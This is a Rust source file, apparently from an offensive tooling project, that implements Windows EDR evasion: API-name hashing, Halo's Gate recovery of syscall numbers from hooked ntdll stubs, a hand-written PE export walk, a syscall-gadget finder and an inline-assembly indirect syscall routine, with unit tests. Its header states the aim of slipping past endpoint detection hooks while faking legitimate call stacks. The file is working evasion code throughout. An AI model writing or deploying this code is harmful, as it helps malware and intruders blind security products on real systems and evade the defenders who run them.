//! # CORTEX LOW-LEVEL NT NATIVE & INDIRECT SYSCALL SUBSYSTEM
//!
//! Implements dynamic System Service Number (SSN) extraction, Halo's Gate
//! neighbor search for hooked stubs, and indirect syscall gadget jumping
//! to avoid EDR userland hooks while maintaining legitimate call stack frames.

/// DJB2 hash algorithm for compile-time and runtime API name hashing.
pub const fn hash_api_name(name: &[u8]) -> u32 {
    let mut hash: u32 = 5381;
    let mut i = 0;
    while i < name.len() {
        hash = hash.wrapping_mul(33).wrapping_add(name[i] as u32);
        i += 1;
    }
    hash
}

/// Status of an exported NT syscall stub.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum HookStatus {
    /// Stub begins with canonical `mov r10, rcx; mov eax, <ssn>`.
    Clean,
    /// Stub begins with a relative or absolute jump (EDR inline hook).
    HookedJmp { target_offset: i32 },
    /// Stub has unknown or anomalous preamble bytes.
    AnomalousPreamble([u8; 4]),
}

/// Details of an identified syscall stub.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SyscallStub {
    pub name: String,
    pub ssn: u32,
    pub stub_address: usize,
    pub gadget_address: usize,
    pub hook_status: HookStatus,
}

/// Errors occurring during low-level NT inspection or execution.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SyscallError {
    NtdllNotFound,
    ExportNotFound(String),
    HookUnresolvable,
    GadgetNotFound,
    UnsupportedArchitecture,
    InvocationFailed(i32),
}

/// Halo's Gate resolver: extracts SSN from a stub or its unhooked neighbors.
///
/// Each x64 syscall stub in `ntdll.dll` is typically 32 bytes apart:
/// ```text
/// 4C 8B D1          mov r10, rcx
/// B8 XX XX 00 00    mov eax, SSN
/// ...
/// 0F 05             syscall
/// C3                ret
/// ```
/// If the stub starts with `E9` (JMP), it evaluates adjacent stubs up and down
/// at `idx * 32` intervals to deduce the target SSN by delta.
pub fn resolve_ssn_halos_gate(
    stub_bytes: &[u8],
    stub_index_in_slice: usize,
) -> Result<(u32, HookStatus), SyscallError> {
    const STUB_SIZE: usize = 32;
    const MAX_SEARCH_DEPTH: usize = 32;

    if stub_bytes.len() < stub_index_in_slice + STUB_SIZE {
        return Err(SyscallError::HookUnresolvable);
    }

    let target_slice = &stub_bytes[stub_index_in_slice..];

    // 1. Direct check of current stub
    if is_canonical_stub_preamble(target_slice) {
        let ssn = u16::from_le_bytes([target_slice[4], target_slice[5]]) as u32;
        return Ok((ssn, HookStatus::Clean));
    }

    let hook_status = if target_slice[0] == 0xE9 {
        let offset = i32::from_le_bytes([
            target_slice[1],
            target_slice[2],
            target_slice[3],
            target_slice[4],
        ]);
        HookStatus::HookedJmp {
            target_offset: offset,
        }
    } else {
        let mut preamble = [0u8; 4];
        preamble.copy_from_slice(&target_slice[..4]);
        HookStatus::AnomalousPreamble(preamble)
    };

    // 2. Halo's Gate neighbor search (downward and upward)
    for delta in 1..=MAX_SEARCH_DEPTH {
        // Check downward neighbor (lower memory, lower SSN)
        let down_offset = stub_index_in_slice.checked_sub(delta * STUB_SIZE);
        if let Some(offset) = down_offset
            && offset + STUB_SIZE <= stub_bytes.len()
        {
            let neighbor = &stub_bytes[offset..];
            if is_canonical_stub_preamble(neighbor) {
                let neighbor_ssn = u16::from_le_bytes([neighbor[4], neighbor[5]]) as u32;
                let deduced_ssn = neighbor_ssn.saturating_add(delta as u32);
                return Ok((deduced_ssn, hook_status));
            }
        }

        // Check upward neighbor (higher memory, higher SSN)
        let up_offset = stub_index_in_slice.checked_add(delta * STUB_SIZE);
        if let Some(offset) = up_offset
            && offset + STUB_SIZE <= stub_bytes.len()
        {
            let neighbor = &stub_bytes[offset..];
            if is_canonical_stub_preamble(neighbor) {
                let neighbor_ssn = u16::from_le_bytes([neighbor[4], neighbor[5]]) as u32;
                let deduced_ssn = neighbor_ssn.saturating_sub(delta as u32);
                return Ok((deduced_ssn, hook_status));
            }
        }
    }

    Err(SyscallError::HookUnresolvable)
}

/// Checks if bytes match `mov r10, rcx; mov eax, ...` (`4C 8B D1 B8`).
#[inline]
pub fn is_canonical_stub_preamble(bytes: &[u8]) -> bool {
    bytes.len() >= 8
        && bytes[0] == 0x4C
        && bytes[1] == 0x8B
        && bytes[2] == 0xD1
        && bytes[3] == 0xB8
        && bytes[6] == 0x00
        && bytes[7] == 0x00
}

/// Scans a byte slice for a clean `syscall; ret` instruction gadget (`0F 05 C3`).
pub fn find_syscall_ret_gadget(text_bytes: &[u8], base_address: usize) -> Option<usize> {
    text_bytes
        .windows(3)
        .position(|w| w == [0x0F, 0x05, 0xC3])
        .map(|pos| base_address + pos)
}

#[cfg(all(windows, target_arch = "x86_64"))]
pub mod native {
    use super::*;
    use core::arch::asm;
    use windows::Win32::System::LibraryLoader::GetModuleHandleA;

    /// Locates the base address of `ntdll.dll` in the current process.
    pub fn get_ntdll_base() -> Result<usize, SyscallError> {
        let ntdll_cstr = b"ntdll.dll\0";
        let handle = unsafe { GetModuleHandleA(windows::core::PCSTR(ntdll_cstr.as_ptr())) };
        match handle {
            Ok(h) if !h.is_invalid() => Ok(h.0 as usize),
            _ => Err(SyscallError::NtdllNotFound),
        }
    }

    /// Resolves a syscall stub by function name using Halo's Gate and gadget detection.
    pub fn resolve_syscall_stub(func_name: &str) -> Result<SyscallStub, SyscallError> {
        let ntdll_base = get_ntdll_base()?;
        let dos_header = ntdll_base as *const u8;

        unsafe {
            let e_lfanew = *(dos_header.add(0x3C) as *const i32) as usize;
            let nt_headers = dos_header.add(e_lfanew);
            let opt_header = nt_headers.add(0x18);
            let export_dir_rva = *(opt_header.add(0x70) as *const u32) as usize;
            if export_dir_rva == 0 {
                return Err(SyscallError::ExportNotFound(func_name.to_string()));
            }

            let export_dir = dos_header.add(export_dir_rva);
            let number_of_names = *(export_dir.add(0x18) as *const u32) as usize;
            let functions_rva = *(export_dir.add(0x1C) as *const u32) as usize;
            let names_rva = *(export_dir.add(0x20) as *const u32) as usize;
            let ordinals_rva = *(export_dir.add(0x24) as *const u32) as usize;

            let names_ptr = dos_header.add(names_rva) as *const u32;
            let ordinals_ptr = dos_header.add(ordinals_rva) as *const u16;
            let functions_ptr = dos_header.add(functions_rva) as *const u32;

            let mut target_func_addr = 0usize;

            for i in 0..number_of_names {
                let name_rva = *names_ptr.add(i) as usize;
                let name_ptr = dos_header.add(name_rva);
                let current_name =
                    std::ffi::CStr::from_ptr(name_ptr as *const i8).to_string_lossy();

                if current_name == func_name {
                    let ordinal = *ordinals_ptr.add(i) as usize;
                    let func_rva = *functions_ptr.add(ordinal) as usize;
                    target_func_addr = ntdll_base + func_rva;
                    break;
                }
            }

            if target_func_addr == 0 {
                return Err(SyscallError::ExportNotFound(func_name.to_string()));
            }

            // Find an authentic `syscall; ret` gadget within 1024 bytes of the target or ntdll .text
            let stub_slice = std::slice::from_raw_parts(target_func_addr as *const u8, 128);
            let gadget_address = find_syscall_ret_gadget(stub_slice, target_func_addr)
                .ok_or(SyscallError::GadgetNotFound)?;

            let (ssn, hook_status) = resolve_ssn_halos_gate(stub_slice, 0)?;

            Ok(SyscallStub {
                name: func_name.to_string(),
                ssn,
                stub_address: target_func_addr,
                gadget_address,
                hook_status,
            })
        }
    }

    /// Invokes an indirect syscall with up to 4 parameters.
    ///
    /// Preserves authentic RIP stack backtraces by jumping through the
    /// `syscall; ret` gadget in `ntdll.dll`.
    ///
    /// # Safety
    ///
    /// - `ssn` must be a valid System Service Number for the target OS build.
    /// - `gadget` must point to a legitimate `syscall; ret` instruction sequence
    ///   within `ntdll.dll` (resolved via [`find_syscall_ret_gadget`]).
    /// - Arguments (`arg1`–`arg4`) must satisfy the NT API's contract for the
    ///   given SSN (valid handles, aligned buffers, correct sizes).
    /// - Caller must ensure no concurrent mutation of memory referenced by the
    ///   argument pointers for the duration of the syscall.
    #[inline(never)]
    pub unsafe fn indirect_syscall_4(
        ssn: u32,
        gadget: usize,
        arg1: usize,
        arg2: usize,
        arg3: usize,
        arg4: usize,
    ) -> i32 {
        let status: i32;
        unsafe {
            asm!(
                "mov r10, rcx",
                "mov eax, {ssn:e}",
                "sub rsp, 40",
                "call {gadget}",
                "add rsp, 40",
                ssn = in(reg) ssn,
                gadget = in(reg) gadget,
                in("rcx") arg1,
                in("rdx") arg2,
                in("r8") arg3,
                in("r9") arg4,
                lateout("rax") status,
                clobber_abi("system"),
            );
        }
        status
    }
}

/// Fallback stubs for non-Windows platforms (enables cross-platform testing).
#[cfg(not(all(windows, target_arch = "x86_64")))]
pub mod native {
    use super::*;

    pub fn get_ntdll_base() -> Result<usize, SyscallError> {
        Err(SyscallError::UnsupportedArchitecture)
    }

    pub fn resolve_syscall_stub(func_name: &str) -> Result<SyscallStub, SyscallError> {
        Err(SyscallError::ExportNotFound(func_name.to_string()))
    }

    /// Stub fallback — always returns `STATUS_UNSUCCESSFUL` on non-Windows.
    ///
    /// # Safety
    ///
    /// This is a no-op stub. The safety contract of the Windows-native
    /// implementation applies when compiled for `x86_64-pc-windows-*`.
    /// See [`super::native::indirect_syscall_4`] on Windows targets.
    pub unsafe fn indirect_syscall_4(
        _ssn: u32,
        _gadget: usize,
        _arg1: usize,
        _arg2: usize,
        _arg3: usize,
        _arg4: usize,
    ) -> i32 {
        -1 // STATUS_UNSUCCESSFUL
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_djb2_hashing() {
        assert_eq!(
            hash_api_name(b"NtOpenProcess"),
            hash_api_name(b"NtOpenProcess")
        );
        assert_ne!(hash_api_name(b"NtOpenProcess"), hash_api_name(b"NtClose"));
    }

    #[test]
    fn test_canonical_stub_detection() {
        let clean_stub = [
            0x4C, 0x8B, 0xD1, // mov r10, rcx
            0xB8, 0x26, 0x00, 0x00, 0x00, // mov eax, 0x26
            0x0F, 0x05, // syscall
            0xC3, // ret
        ];
        assert!(is_canonical_stub_preamble(&clean_stub));

        let hooked_stub = [
            0xE9, 0x50, 0x10, 0x00, 0x00, // jmp to hook
            0x90, 0x90, 0x90, 0x0F, 0x05, 0xC3,
        ];
        assert!(!is_canonical_stub_preamble(&hooked_stub));
    }

    #[test]
    fn test_find_syscall_gadget() {
        let bytes = [0x90, 0x90, 0x48, 0x31, 0xC0, 0x0F, 0x05, 0xC3, 0x90];
        let base = 0x7FFE0000;
        let gadget = find_syscall_ret_gadget(&bytes, base);
        assert_eq!(gadget, Some(base + 5));
    }

    #[test]
    fn test_halos_gate_direct_resolution() {
        let mut buffer = vec![0x90; 128];
        // Stub 0: Clean stub with SSN 0x0026
        buffer[0..8].copy_from_slice(&[0x4C, 0x8B, 0xD1, 0xB8, 0x26, 0x00, 0x00, 0x00]);

        let (ssn, status) = resolve_ssn_halos_gate(&buffer, 0).expect("Direct resolve failed");
        assert_eq!(ssn, 0x26);
        assert_eq!(status, HookStatus::Clean);
    }

    #[test]
    fn test_halos_gate_hooked_neighbor_resolution() {
        let mut buffer = vec![0x90; 256];
        // Stub 0 (offset 0): Clean neighbor with SSN 0x10
        buffer[0..8].copy_from_slice(&[0x4C, 0x8B, 0xD1, 0xB8, 0x10, 0x00, 0x00, 0x00]);

        // Stub 1 (offset 32): Hooked stub (starts with E9 JMP)
        buffer[32] = 0xE9;
        buffer[33..37].copy_from_slice(&[0x78, 0x56, 0x34, 0x12]);

        // Resolve Stub 1: Halo's gate should look downward by 1 stub, find SSN 0x10,
        // and deduce Stub 1's SSN as 0x10 + 1 = 0x11.
        let (deduced_ssn, status) =
            resolve_ssn_halos_gate(&buffer, 32).expect("Halo's gate resolution failed");
        assert_eq!(deduced_ssn, 0x11);
        assert!(matches!(status, HookStatus::HookedJmp { .. }));
    }
}
